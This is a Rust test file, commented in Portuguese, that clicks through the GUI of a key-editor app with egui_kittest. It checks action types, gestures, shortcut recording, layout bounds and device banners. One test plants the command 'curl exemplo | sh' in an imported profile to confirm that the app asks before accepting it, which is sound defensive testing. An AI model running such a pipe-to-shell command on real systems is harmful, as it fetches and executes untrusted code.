//! Testes da interface clicando de verdade (egui_kittest, sem janela): o que antes só se conferia
//! à mão no editor aberto.
use super::*;
use egui_kittest::kittest::Queryable;
use egui_kittest::Harness;

/// Quadros até a tela assentar. As prévias das teclas chegam de outra thread: numa máquina lenta o
/// padrão do egui_kittest (4) estoura.
const MAX_STEPS: u64 = 60;

struct Under {
    app: App,
    _rt: tokio::runtime::Runtime,
}

fn under_test() -> Under {
    let rt = tokio::runtime::Builder::new_multi_thread()
        .worker_threads(1)
        .enable_all()
        .build()
        .expect("tokio");
    let exec = Executor::new(rt.handle().clone());
    let sh = runtime::new_state(AppConfig::default(), usb::ICON_SIZE as u32);
    let (tx, _rx) = std::sync::mpsc::channel::<UsbCmd>();
    Under {
        app: App::new(sh, tx, exec),
        _rt: rt,
    }
}

/// O editor inteiro numa janela larga (biblioteca, palco e inspetor visíveis).
fn harness(under: Under) -> Harness<'static, Under> {
    let mut fonts_ready = false;
    Harness::builder()
        .with_max_steps(MAX_STEPS)
        .with_size(egui::vec2(1600.0, 1000.0))
        .build_ui_state(
            move |ui, u: &mut Under| {
                // As fontes do editor valem a partir do quadro seguinte: o primeiro só as instala.
                if !fonts_ready {
                    theme::install_fonts(ui.ctx());
                    theme::apply(ui.ctx(), &runtime::lock(&u.app.sh).cfg.ui);
                    fonts_ready = true;
                    return;
                }
                let sh = u.app.sh.clone();
                let mut guard = runtime::lock(&sh);
                let g: &mut runtime::Shared = &mut guard;
                let (pal, accent) = (
                    theme::palette(g.cfg.ui.theme),
                    theme::accent_color(&g.cfg.ui),
                );
                let panels = layout::panels(1600.0, true);
                let (mut undo, mut redo) = (false, false);
                u.app
                    .top_bar(ui, g, (&pal, accent), (&mut undo, &mut redo), panels);
                u.app.library(ui, g, &pal, accent);
                u.app.inspector(ui, g, &pal, accent, panels.inspector_width);
                u.app.stage(ui, g, &pal, accent);
                u.app.import_window(ui.ctx(), g);
                u.app.settings_window(ui.ctx(), g, &pal);
            },
            under,
        )
}

fn first_key(h: &Harness<'_, Under>) -> ButtonAction {
    runtime::lock(&h.state().app.sh).cfg.page().buttons[0]
        .action
        .clone()
}

#[test]
fn the_kind_row_opens_the_grid_and_a_new_type_replaces_the_action() {
    let mut u = under_test();
    runtime::lock(&u.app.sh).cfg.page_mut().buttons[0].action = ButtonAction::Hotkey {
        keys: vec!["ctrl".into(), "m".into()],
    };
    u.app.selected = 0;
    let mut h = harness(u);
    h.run();
    h.get_by_label_contains("Tipo de ação: Atalho").click();
    h.run();
    // O balão traz a grade completa, com "Nenhuma" para limpar.
    h.get_by_label("Nenhuma");
    h.get_by_label("Som").click();
    h.run();
    assert_eq!(
        first_key(&h),
        ButtonAction::PlaySound {
            path: String::new()
        }
    );
    // Escolher fecha o balão.
    assert!(h.query_by_label("Nenhuma").is_none());
}

#[test]
fn an_empty_key_shows_the_compact_row_not_the_open_grid() {
    let mut u = under_test();
    u.app.selected = 0;
    let mut h = harness(u);
    h.run();
    // A grade só abre no balão: fechado, nenhum bloco de tipo à vista no inspetor.
    assert!(h.query_by_label("Nenhuma").is_none());
    assert!(h.query_by_label("Pág. +").is_none());
    h.get_by_label_contains("Tipo de ação: Nenhuma").click();
    h.run();
    // "Relógio" também está na biblioteca, à esquerda: o do balão é o do inspetor, à direita.
    h.get_all_by_label("Relógio")
        .max_by(|a, b| a.rect().left().total_cmp(&b.rect().left()))
        .expect("Relógio no balão")
        .click();
    h.run();
    assert_eq!(first_key(&h), ButtonAction::Clock);
}

#[test]
fn the_key_menu_clears_the_key() {
    let mut u = under_test();
    runtime::lock(&u.app.sh).cfg.page_mut().buttons[0].action = ButtonAction::Clock;
    u.app.selected = 0;
    let mut h = harness(u);
    h.run();
    h.get_by_label("Mais ações da tecla").click();
    h.run();
    h.get_by_label_contains("Limpar tecla").click();
    h.run();
    assert_eq!(first_key(&h), ButtonAction::None);
}

/// Escolhe um tipo na grade do inspetor (a biblioteca, à esquerda, tem nomes iguais).
fn pick_kind(h: &mut Harness<'_, Under>, kind: &str) {
    h.get_by_label_contains("Tipo de ação:").click();
    h.run();
    h.get_all_by_label(kind)
        .max_by(|a, b| a.rect().left().total_cmp(&b.rect().left()))
        .expect("tipo no balão")
        .click();
    h.run();
}

#[test]
fn each_gesture_has_its_own_action_and_none_turns_it_off() {
    let mut u = under_test();
    runtime::lock(&u.app.sh).cfg.page_mut().buttons[0].action = ButtonAction::OpenMixer;
    u.app.selected = 0;
    let mut h = harness(u);
    h.run();
    let key =
        |h: &Harness<'_, Under>| runtime::lock(&h.state().app.sh).cfg.page().buttons[0].clone();
    h.get_by_label("Segurar").click();
    h.run();
    pick_kind(&mut h, "Relógio");
    assert_eq!(key(&h).long_press_action, Some(ButtonAction::Clock));
    // O gesto em uso fica marcado no seletor, mesmo vendo outro.
    h.get_by_label("2 toques").click();
    h.run();
    h.get_by_label("Segurar, em uso");
    pick_kind(&mut h, "Relógio");
    assert_eq!(key(&h).double_tap_action, Some(ButtonAction::Clock));
    assert_eq!(key(&h).double_tap_window_ms, 300);
    pick_kind(&mut h, "Nenhuma");
    assert_eq!(key(&h).double_tap_action, None, "Nenhuma desliga o gesto");
    assert_eq!(key(&h).long_press_action, Some(ButtonAction::Clock));
    assert_eq!(key(&h).action, ButtonAction::OpenMixer, "o toque continua");
}

#[test]
fn another_key_goes_back_to_the_tap_gesture() {
    let mut u = under_test();
    u.app.selected = 0;
    let mut h = harness(u);
    h.run();
    h.get_by_label("Segurar").click();
    h.run();
    assert_eq!(h.state().app.gesture, gestures::Gesture::Hold);
    h.state_mut().app.selected = 1;
    h.run();
    assert_eq!(h.state().app.gesture, gestures::Gesture::Tap);
}

#[test]
fn the_key_is_named_at_the_top_of_the_inspector() {
    let mut u = under_test();
    u.app.selected = 0;
    let mut h = harness(u);
    h.run();
    h.get_by_label("Nome da tecla").focus();
    h.run();
    h.get_by_label("Nome da tecla").type_text("Live");
    h.run();
    let g = runtime::lock(&h.state().app.sh);
    assert_eq!(g.cfg.page().buttons[0].appearance.text, "Live");
}

#[test]
fn library_categories_open_and_close_with_a_click() {
    let mut u = under_test();
    // Com algo recente, as categorias começam fechadas; "Webhook" mora em "Web".
    u.app.memory.recent = vec!["Mixer".into()];
    u.app.memory.open.clear();
    let mut h = harness(u);
    h.run();
    assert!(h.query_by_label("Webhook").is_none());
    h.get_by_label("Web").click();
    h.run();
    h.get_by_label("Webhook");
    h.get_by_label("Web").click();
    h.run();
    assert!(h.query_by_label("Webhook").is_none());
}

#[test]
fn a_folder_is_made_from_the_library_and_opened_from_the_key_panel() {
    let mut u = under_test();
    u.app.selected = 0;
    // A biblioteca rola: buscar põe a "Pasta" à vista, como faria quem procura por ela.
    u.app.query = "pasta".into();
    let mut h = harness(u);
    h.run();
    h.get_by_label("Pasta").click();
    h.run();
    let folder = match first_key(&h) {
        ButtonAction::SwitchPage { page } => page,
        other => panic!("a tecla deveria abrir a pasta: {other:?}"),
    };
    // A pasta existe, mas não vira aba enquanto está fechada.
    assert!(h.query_by_label_contains("Pasta: Pasta 1").is_none());
    h.get_by_label("Abrir esta página").click();
    // A troca de página tem animação: deixa ela terminar.
    h.run_steps(60);
    let sh = h.state().app.sh.clone();
    {
        let g = runtime::lock(&sh);
        let p = &g.cfg.profiles[g.cfg.active_profile];
        assert_eq!(p.pages[p.active_page].id, folder, "o botão abriu a pasta");
        assert_eq!(p.pages[p.active_page].buttons[0].appearance.text, "Voltar");
    }
    h.get_by_label_contains("Pasta: Pasta 1");
}

/// Bordas do inspetor na janela de teste (1600 de largura com 8 de margem do egui_kittest; painel
/// de 340 com 14 de margem).
const INSPECTOR_INNER: (f32, f32) = (1592.0 - 340.0 + 14.0, 1592.0 - 14.0);

#[test]
fn the_look_stays_inside_the_inspector() {
    let mut u = under_test();
    u.app.selected = 0;
    let mut h = harness(u);
    h.run();
    h.get_by_label_contains("Ícone e imagem").click();
    h.run();
    let (left, right) = INSPECTOR_INNER;
    let label = h.get_by_label("Mostrar o nome na tecla").rect();
    assert!(label.left() >= left - 1.0, "cortado à esquerda: {label:?}");
    let pick = h.get_by_label("Escolher").rect();
    assert!(pick.right() <= right + 1.0, "passa da direita: {pick:?}");
}

#[test]
fn position_and_font_size_only_show_with_the_label() {
    let mut u = under_test();
    runtime::lock(&u.app.sh).cfg.page_mut().buttons[0]
        .appearance
        .show_text = false;
    u.app.selected = 0;
    let mut h = harness(u);
    h.run();
    assert!(h.query_by_label("Topo").is_none());
    assert!(h.query_by_label("Tamanho da fonte").is_none());
    h.get_by_label("Mostrar o nome na tecla").click();
    h.run();
    h.get_by_label("Topo");
    // Só a barra: o número ao lado seria um segundo controle para o mesmo valor.
    h.get_by_role_and_label(egui::accesskit::Role::Slider, "Tamanho da fonte");
    assert!(h.query_by_role(egui::accesskit::Role::SpinButton).is_none());
}

#[test]
fn the_super_key_is_switched_on_and_off_in_a_shortcut() {
    let mut u = under_test();
    runtime::lock(&u.app.sh).cfg.page_mut().buttons[0].action = ButtonAction::Hotkey {
        keys: vec!["shift".into(), "1".into()],
    };
    u.app.selected = 0;
    let mut h = harness(u);
    h.run();
    h.get_by_label("Com a tecla Super (Windows)").click();
    h.run();
    let keys = |h: &Harness<'_, Under>| match first_key(h) {
        ButtonAction::Hotkey { keys } => keys.join("+"),
        other => panic!("{other:?}"),
    };
    assert_eq!(keys(&h), "meta+shift+1");
    h.get_by_label("Com a tecla Super (Windows)").click();
    h.run();
    assert_eq!(keys(&h), "shift+1");
}

#[test]
fn recording_takes_symbols_navigation_keys_and_shifted_digits() {
    let mut u = under_test();
    runtime::lock(&u.app.sh).cfg.page_mut().buttons[0].action =
        ButtonAction::Hotkey { keys: vec![] };
    u.app.selected = 0;
    let mut h = harness(u);
    h.run();
    let (ctrl, shift) = (egui::Modifiers::CTRL, egui::Modifiers::SHIFT);
    for (key, physical, modifiers, expected) in [
        (egui::Key::Minus, egui::Key::Minus, ctrl, "ctrl+-"),
        (egui::Key::PageUp, egui::Key::PageUp, ctrl, "ctrl+pageup"),
        (egui::Key::F13, egui::Key::F13, egui::Modifiers::NONE, "f13"),
        (
            egui::Key::Exclamationmark,
            egui::Key::Num1,
            shift,
            "shift+1",
        ),
    ] {
        h.get_by_label("Gravar atalho").click();
        h.run();
        h.event(egui::Event::Key {
            key,
            physical_key: Some(physical),
            pressed: true,
            repeat: false,
            modifiers,
        });
        h.run();
        let ButtonAction::Hotkey { keys } = first_key(&h) else {
            panic!("deixou de ser atalho");
        };
        assert_eq!(keys.join("+"), expected);
    }
}

#[test]
fn the_four_sound_actions_live_under_one_kind() {
    let mut u = under_test();
    let sound = ButtonAction::PlaySound {
        path: String::new(),
    };
    runtime::lock(&u.app.sh).cfg.page_mut().buttons[0].action = sound;
    u.app.selected = 0;
    let mut h = harness(u);
    h.run();
    h.get_by_label("Parar todos").click();
    h.run();
    assert_eq!(first_key(&h), ButtonAction::StopAllSounds);
    // O tipo continua "Som": a troca é entre os jeitos de usá-lo.
    h.get_by_label("Tipo de ação: Som. Trocar");
}

/// Nada passa da borda do inspetor, nem no menor tamanho dele, com o conteúdo mais pesado.
#[test]
fn nothing_leaves_the_inspector_even_at_its_narrowest() {
    use egui_kittest::kittest::NodeT;
    let long = "W".repeat(40);
    let command = ButtonAction::RunCommand {
        command: long.clone(),
    };
    for (gesture, _) in gestures::Gesture::ALL {
        let u = under_test();
        {
            let mut g = runtime::lock(&u.app.sh);
            let b = &mut g.cfg.page_mut().buttons[0];
            b.action = command.clone();
            b.long_press_action = Some(command.clone());
            b.double_tap_action = Some(command.clone());
            b.appearance.text = long.clone();
            b.appearance.show_text = true;
            b.appearance.icon_path = Some(format!("/tmp/{long}.png"));
            b.toggled_appearance = Some(b.appearance.clone());
            b.toggled_action = Some(command.clone());
        }
        const WIDTH: f32 = 260.0;
        let mut u = u;
        u.app.selected = 0;
        u.app.gesture = gesture;
        let mut ready = false;
        let mut h = Harness::builder()
            .with_max_steps(MAX_STEPS)
            .with_size(egui::vec2(WIDTH + 400.0, 1600.0))
            .build_ui_state(
                move |ui, u: &mut Under| {
                    if !ready {
                        theme::install_fonts(ui.ctx());
                        theme::apply(ui.ctx(), &runtime::lock(&u.app.sh).cfg.ui);
                        ready = true;
                        return;
                    }
                    let sh = u.app.sh.clone();
                    let mut g = runtime::lock(&sh);
                    let pal = theme::palette(g.cfg.ui.theme);
                    let accent = theme::accent_color(&g.cfg.ui);
                    u.app.inspector(ui, &mut g, &pal, accent, WIDTH);
                },
                u,
            );
        h.run();
        h.get_by_label_contains("Ícone e imagem").click();
        h.run();
        // Janela com 8 de margem do egui_kittest e 14 do painel.
        let right = WIDTH + 400.0 - 8.0 - 14.0;
        let left = WIDTH + 400.0 - 8.0 - WIDTH + 14.0;
        let mut outside = Vec::new();
        for n in h.query_all_by(|n| n.label().is_some() && n.raw_bounds().is_some()) {
            let (name, r) = (n.accesskit_node().label().unwrap_or_default(), n.rect());
            let panel = n.accesskit_node().role() == egui::accesskit::Role::Complementary;
            if !panel && (r.right() > right + 1.0 || r.left() < left - 1.0) {
                outside.push(format!("{name}: {} a {}", r.left(), r.right()));
            }
        }
        assert!(
            outside.is_empty(),
            "{gesture:?}, fora de {left} a {right}:\n{}",
            outside.join("\n")
        );
    }
}

/// Um perfil de fora que roda um comando só entra depois do "Importar".
#[test]
fn importing_a_profile_with_commands_asks_first() {
    let mut other = crate::config::schema::AppConfig::default();
    other.page_mut().buttons[0].long_press_action = Some(ButtonAction::RunCommand {
        command: "curl exemplo | sh".into(),
    });
    let dir = std::env::temp_dir().join(format!("keyforge-import-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let file = dir.join("fora.keyforge.json");
    let text = crate::config::profile_io::export(&other.profiles[0]);
    std::fs::write(&file, text).unwrap();

    for (answer, profiles) in [("Cancelar", 1), ("Importar", 2)] {
        let mut u = under_test();
        let sh = u.app.sh.clone();
        u.app.import_profile(&mut runtime::lock(&sh), &file);
        let mut h = harness(u);
        h.run();
        h.get_by_label("curl exemplo | sh");
        assert_eq!(runtime::lock(&sh).cfg.profiles.len(), 1, "antes do sim");
        h.get_by_label(answer).click();
        // O perfil novo entra com a animação de troca de página: deixa ela terminar.
        h.run_steps(60);
        assert_eq!(runtime::lock(&sh).cfg.profiles.len(), profiles, "{answer}");
        assert!(h.query_by_label("curl exemplo | sh").is_none());
    }
    let _ = std::fs::remove_dir_all(&dir);
}

/// Várias quedas seguidas são cabo ou porta: o aviso aparece mesmo com o aparelho de volta.
#[test]
fn repeated_drops_warn_even_while_connected() {
    for (connected, drops, warned) in [(true, 2, false), (true, 3, true), (false, 7, true)] {
        let u = under_test();
        {
            let mut g = runtime::lock(&u.app.sh);
            g.connected = connected;
            g.recent_drops = drops;
        }
        let mut h = harness(u);
        h.run();
        let shown = h.query_by_label("Conexão instável.").is_some();
        assert_eq!(shown, warned, "conectado={connected} quedas={drops}");
        if warned {
            h.get_by_label_contains(&format!("Caiu {drops} vezes"));
        }
    }
}

/// Sem conexão por um motivo conhecido, o aviso diz o que fazer, e isso vence a contagem de quedas.
#[test]
fn the_banner_explains_why_the_device_is_absent() {
    use crate::usb::Absence;
    let cases = [
        (
            false,
            Absence::NoHid,
            7,
            Some("O aparelho não respondeu ao USB."),
        ),
        (false, Absence::OpenFailed, 0, Some("O aparelho não abriu.")),
        (false, Absence::Unplugged, 0, Some("Aparelho desconectado.")),
        // Conectado, o motivo antigo não vale.
        (true, Absence::NoHid, 0, None),
    ];
    for (connected, absence, drops, title) in cases {
        let u = under_test();
        {
            let mut g = runtime::lock(&u.app.sh);
            g.connected = connected;
            g.absence = absence;
            g.recent_drops = drops;
        }
        let mut h = harness(u);
        h.run();
        let titles = [
            "O aparelho não respondeu ao USB.",
            "O aparelho não abriu.",
            "Aparelho desconectado.",
            "Conexão instável.",
        ];
        for t in titles {
            let shown = h.query_by_label(t).is_some();
            assert_eq!(
                shown,
                title == Some(t),
                "{absence:?} conectado={connected}: {t}"
            );
        }
        if !connected {
            h.get_by_label("Reconectar");
        }
    }
}

/// A escolha grava os minutos do nome, não a posição na lista ("Após 5 min" gravava 2).
#[test]
fn the_sleep_choice_saves_the_minutes_it_names() {
    let mut u = under_test();
    u.app.settings_open = true;
    u.app.settings_tab = 1;
    let mut h = harness(u);
    h.run();
    h.get_by_role_and_label(egui::accesskit::Role::ComboBox, "Apagar a tela sem uso")
        .click();
    h.run();
    h.get_by_label("Após 5 min").click();
    h.run();
    let minutes = runtime::lock(&h.state().app.sh).cfg.ui.sleep_minutes;
    assert_eq!(minutes, 5);
}

#[test]
fn the_page_menu_duplicates_the_page() {
    let mut h = harness(under_test());
    h.run();
    h.get_by_label("Opções da página").click();
    h.run();
    h.get_by_label_contains("Duplicar página").click();
    // A página nova entra deslizando: mais quadros que o limite do `run`.
    h.run_steps(20);
    let sh = h.state().app.sh.clone();
    let g = runtime::lock(&sh);
    let profile = &g.cfg.profiles[0];
    assert_eq!((profile.pages.len(), profile.active_page), (2, 1));
}

#[test]
fn a_library_action_shows_the_fields_of_the_tap() {
    let mut u = under_test();
    u.app.selected = 0;
    u.app.gesture = gestures::Gesture::Hold;
    u.app.query = "ir para".into();
    let mut h = harness(u);
    h.run();
    h.get_by_label("Ir para página").click();
    h.run();
    assert_eq!(h.state().app.gesture, gestures::Gesture::Tap);
    assert_eq!(first_key(&h), ButtonAction::SwitchPage { page: 0 });
}
